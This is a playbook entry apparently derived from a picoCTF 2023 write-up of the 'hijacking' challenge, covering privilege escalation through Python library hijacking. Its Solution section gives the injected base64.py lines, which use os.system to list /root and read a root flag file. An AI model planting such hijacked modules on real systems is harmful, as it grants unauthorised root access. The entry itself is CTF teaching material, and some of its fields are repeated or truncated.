# hijacking

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-172222EB709A258B`
> Repository: snwau/picoCTF-2023-Writeup
> Original path: Binary Exploitation/hijacking/hijacking.md
> Source: https://github.com/snwau/picoCTF-2023-Writeup/blob/a0564b2c6a2df9d4aee70d9b635f44655a367300/Binary%20Exploitation/hijacking/hijacking.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** Unknown
**Difficulty:** 

## Description

200 points Category: Binary Exploitation Tags : #python #privilegeescalation #libraryhijack

## Concept

200 points Category: Binary Exploitation Tags : #python #privilegeescalation #libraryhijack

## Objective

Reproduce the documented solution for hijacking and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution

## Tools

python, file

## Phases

### exploitation: Solution

The solution below includes my prototyping, proof of concept and exploration to confirm privelige escalation and to assist in finding the flag, hence is not a "minimal" solution, but is presented as was used during the event. The following lines were added to the top of /lib/python3.8/base64.py : import os print('Hello World!') os.system('whoami') os.system('ls -al /root > /home/picoctf/r.txt') os.system('cat /root/.flag.txt') Now running the .server.py script with the modified base64 import mod

**Expected:** output (actual flag value has been redacted for the purposes of this write up) : $ sudo python3 /home/picoctf/.

## Source

- Repository: `snwau/picoCTF-2023-Writeup`
- Path: `Binary Exploitation/hijacking/hijacking.md`
- Commit: `a0564b2c6a2df9d4aee70d9b635f44655a367300`
- URL: https://github.com/snwau/picoCTF-2023-Writeup/blob/a0564b2c6a2df9d4aee70d9b635f44655a367300/Binary%20Exploitation/hijacking/hijacking.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
